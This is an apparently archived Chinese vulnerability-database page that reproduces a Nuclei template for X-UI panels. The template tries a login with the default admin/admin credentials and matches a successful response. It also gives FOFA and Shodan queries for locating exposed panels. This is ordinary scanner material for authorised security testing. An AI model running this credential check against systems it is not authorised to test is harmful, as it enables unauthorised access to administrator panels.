---
title: 'xui-default-login: X-UI - Default Login'
cve: ''
severity: 高危
type: ''
vendor: vaxilu
product: X-UI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xui/xui-default-login.yaml
biupoc_url: https://poc.biu.life/ti/7XDwJPiHK8YK5ta8aZ7NaapvMCu2EALxp5qJwvquIB0JdU_EbSHxReLEwHlpIdXWG5lMU6j6Smo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xui/xui-default-login.yaml
- https://seakfind.github.io/2021/10/10/X-UI/
- https://gist.github.com/imkarimkarim/adb6c5911d22460963b319b81c018942
- https://hub.docker.com/r/d3vilh/x-ui
- https://s4e.io/tools/x-ui-default-login-scanner
- https://kb.bangmod.cloud/how-to-install-x-ui
- https://wiki.crowncloud.net/index.php?How_to_Install_X_UI_Multi_User_Graphical_Management_Panel_on_CentOS_7
---

# xui-default-login: X-UI - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7XDwJPiHK8YK5ta8aZ7NaapvMCu2EALxp5qJwvquIB0JdU_EbSHxReLEwHlpIdXWG5lMU6j6Smo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：X-UI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

X-UI contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: xui-default-login

info:
  name: X-UI - Default Login
  author: dali
  severity: high
  description: |
    X-UI contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://github.com/vaxilu/x-ui
    - https://seakfind.github.io/2021/10/10/X-UI/#:~:text=By%20default%2C%20the%20login%20user,the%20password%20is%20also%20admin%20.
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:a:vaxilu:x-ui:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: title="X-UI Login"
    shodan-query: title:"X-UI Login"
    product: x-ui
    vendor: vaxilu
  tags: x-ui,default-login,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/login"

  - method: POST
    path:
      - "{{BaseURL}}/login"

    headers:
      content-type: application/x-www-form-urlencoded

    body: "username={{username}}&password={{password}}"

    attack: pitchfork
    payloads:
      username:
        - "admin"
      password:
        - "admin"

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - '!contains(http_1_body, "\"success\":true")'
          - 'contains_all(http_2_body, "\"success\":true", "msg\":")'
          - "contains(http_2_header, 'application/json')"
          - "http_2_status_code == 200"
        condition: and
# digest: 4b0a004830460221009db5ad9a707d5b5d1d7d5453f0e073bf0f5a61cafa6a15f215f6af09ce756b090221008092e0e7ff1d0df2d64ee1f83080407d1c64aecc1d06ac992a3fd75a67eae0e1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xui-default-login-x-ui-default-login.yaml`](../../pocs/2025/2025_xui-default-login-x-ui-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xui/xui-default-login.yaml
- https://seakfind.github.io/2021/10/10/X-UI/
- https://gist.github.com/imkarimkarim/adb6c5911d22460963b319b81c018942
- https://hub.docker.com/r/d3vilh/x-ui
- https://s4e.io/tools/x-ui-default-login-scanner
- https://kb.bangmod.cloud/how-to-install-x-ui
- https://wiki.crowncloud.net/index.php?How_to_Install_X_UI_Multi_User_Graphical_Management_Panel_on_CentOS_7
